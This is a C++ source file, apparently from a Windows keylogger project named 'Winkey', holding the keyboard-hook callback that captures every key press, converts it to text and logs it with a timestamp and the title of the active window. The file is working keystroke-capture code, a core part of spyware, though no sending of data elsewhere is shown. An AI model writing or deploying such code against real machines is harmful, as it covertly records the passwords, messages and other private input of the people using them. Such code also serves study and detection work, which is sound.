#include "Winkey.h"
#include <string>

LRESULT CALLBACK KeyboardHook(int nCode, WPARAM wParam, LPARAM lParam)
{
    if (nCode >= 0 && wParam == WM_KEYDOWN)
    {
        auto *kb = reinterpret_cast<KBDLLHOOKSTRUCT *>(lParam);
        HKL hkl = GetKeyboardLayout(0);

        BYTE keyboardState[256];
        GetKeyboardState(keyboardState);

        wchar_t keyBuf[8] = {0};
        char buffer[256] = {0};

        if (ToUnicodeEx(kb->vkCode, kb->scanCode, keyboardState,
                        keyBuf, 8, 0, hkl) > 0)
        {

            if (g_winkey->previousWindow != g_winkey->currentWindow)
            {
                SYSTEMTIME st;
                GetSystemTime(&st);
                LogWindow(st, g_winkey->currentWindow);
                g_winkey->previousWindow = g_winkey->currentWindow;
            }

            WideCharToMultiByte(CP_UTF8, 0, keyBuf, -1, buffer, sizeof(buffer), nullptr, nullptr);

            LogKey(buffer, static_cast<int>(kb->vkCode));
        }
    }
    return CallNextHookEx(g_winkey->hookKeyboard, nCode, wParam, lParam);
}

void CALLBACK WinEventProc(HWINEVENTHOOK, DWORD, HWND hwnd, LONG, LONG, DWORD, DWORD)
{
    char title[256] = {0};
    GetWindowTextA(hwnd, title, sizeof(title));
    g_winkey->currentWindow = title;
}
